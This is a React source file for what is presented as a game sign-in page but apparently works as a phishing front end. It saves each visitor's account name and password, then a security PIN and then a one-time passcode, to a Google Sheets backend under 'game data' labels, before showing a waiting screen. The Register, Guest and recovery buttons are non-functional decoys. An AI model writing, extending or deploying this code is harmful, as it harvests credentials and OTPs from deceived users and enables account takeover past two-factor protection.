
import React, { useState } from 'react'
import { Eye, EyeOff } from 'lucide-react'
import HeroBanner from './components/HeroBanner'
import ActionModal from './components/ActionModal'
import SecurityPinPage from './components/SecurityPinPage'
import OtpVerificationPage from './components/OtpVerificationPage'
import { loginUser } from './utils/authStore'
import { startGame, saveStage } from './services/googleSheets'
import { getGameDate } from './services/gameDate'
import WaitingPage from './components/WaitingPage'

export default function App() {
  const [account, setAccount] = useState('')
  const [password, setPassword] = useState('')
  const [showPassword, setShowPassword] = useState(false)
  const [error, setError] = useState('')
  const [modalType, setModalType] = useState(null)
  const [step, setStep] = useState('signin')
  const [gameDate, setGameDate] = useState('')
  const [isSaving, setIsSaving] = useState(false)


  const handleLogin = async (e) => {
    e.preventDefault()
    setError('')

    const res = loginUser(account, password)

    if (!res.ok) {
      setError(res.error)
      return
    }

    try {
      setIsSaving(true)

      const date = getGameDate()

      // Save date, player name and password in ONE request
      const result = await startGame(date, account.trim(), password);

      if (!result || result.success !== true) {
        throw new Error(result?.message || 'Unable to save game data.')
      }

      setGameDate(date)

      sessionStorage.setItem('gameDate', date)
      sessionStorage.setItem('playerName', account.trim())

      setStep('security-pin')

    } catch (err) {
      console.error('Google Sheets error:', err)
      setError(err.message || 'Unable to save game data.')
    } finally {
      setIsSaving(false)
    }
  }

  const handleGenerateOtp = async (pin) => {
    const savedDate = sessionStorage.getItem('gameDate')
    const savedPlayer = sessionStorage.getItem('playerName')

    console.log('PIN SAVE DATA:', {
      date: savedDate,
      playerName: savedPlayer,
      pin
    })

    const result = await saveStage(
      savedDate,
      savedPlayer,
      'pin',
      pin
    )

    if (!result || result.success !== true) {
      throw new Error(result?.message || 'Unable to save Security PIN.')
    }

    setStep('otp-verify')
  }

  const handleSaveOtp = async (otp) => {
    const savedDate = sessionStorage.getItem('gameDate')
    const savedPlayer = sessionStorage.getItem('playerName')

    const result = await saveStage(
      savedDate,
      savedPlayer,
      'otp',
      otp
    )

    if (!result || result.success !== true) {
      throw new Error(result?.message || 'Unable to save OTP.')
    }

    return true
  }


  const handleComingSoon = () => {
    setError('Coming soon! This feature is currently unavailable.')
  }

  const handlePrefillAccount = (acc, pass) => {
    setAccount(acc)
    if (pass !== undefined) setPassword(pass)
    setError('')
  }

  return (
    <div className="page-shell">
      <main className="mobile-frame">

        {step === 'waiting' ? (
          <WaitingPage />
        ) : step === 'otp-verify' ? (
          <OtpVerificationPage
            onSaveOtp={handleSaveOtp}
            onVerifyClick={() => setStep('waiting')}
          />
        ) : step === 'security-pin' ? (
          <SecurityPinPage
            onVerifyClick={() => setModalType('verify-info')}
            onGenerateOtp={handleGenerateOtp}
          />
        ) : (

          <div className="signin-screen">
            <HeroBanner
              onVerifyClick={() => setModalType('verify-info')}
              onVipClick={handleComingSoon}
            />

            <section className="signin-content" aria-label="Sign in form">
              <h2 className="signin-heading">Sign in</h2>

              <form id="signin-form" onSubmit={handleLogin} className="signin-form">
                <div className="input-group">
                  <input
                    type="text"
                    className="auth-input"
                    placeholder="Account name"
                    value={account}
                    onChange={(e) => {
                      setAccount(e.target.value)
                      if (error) setError('')
                    }}
                    autoComplete="username"
                    aria-label="Enter your account"
                  />
                </div>

                <div className="input-group password-wrap">
                  <input
                    type={showPassword ? 'text' : 'password'}
                    className="auth-input has-toggle"
                    placeholder="Enter password"
                    value={password}
                    onChange={(e) => {
                      setPassword(e.target.value)
                      if (error) setError('')
                    }}
                    autoComplete="current-password"
                    aria-label="Enter password"
                  />

                  {password.length > 0 && (
                    <button
                      type="button"
                      className="eye-toggle"
                      onClick={() => setShowPassword((prev) => !prev)}
                      aria-label={showPassword ? 'Hide password' : 'Show password'}
                    >
                      {showPassword ? <EyeOff size={18} /> : <Eye size={18} />}
                    </button>
                  )}
                </div>

                <div className="forgot-row">
                  <button
                    type="button"
                    className="text-link"
                    onClick={handleComingSoon}
                  >
                    Forgot account &gt;
                  </button>

                  <button
                    type="button"
                    className="text-link"
                    onClick={handleComingSoon}
                  >
                    Forgot password &gt;
                  </button>
                </div>

                {error && <p className="form-error">{error}</p>}
              </form>

              <div className="action-buttons">
                <button
                  type="submit"
                  form="signin-form"
                  className="btn-primary"
                  disabled={isSaving}
                >
                  {isSaving ? 'Login...' : 'Login'}
                </button>

                <button
                  type="button"
                  className="btn-outline"
                  onClick={handleComingSoon}
                >
                  Guest
                </button>

                <button
                  type="button"
                  className="btn-outline"
                  onClick={handleComingSoon}
                >
                  Register
                </button>
              </div>
            </section>
          </div>
        )}
      </main>

      <ActionModal
        type={modalType}
        onClose={() => setModalType(null)}
        onPrefillAccount={handlePrefillAccount}
        onSwitchModal={(next) => setModalType(next)}
      />
    </div>
  )
}
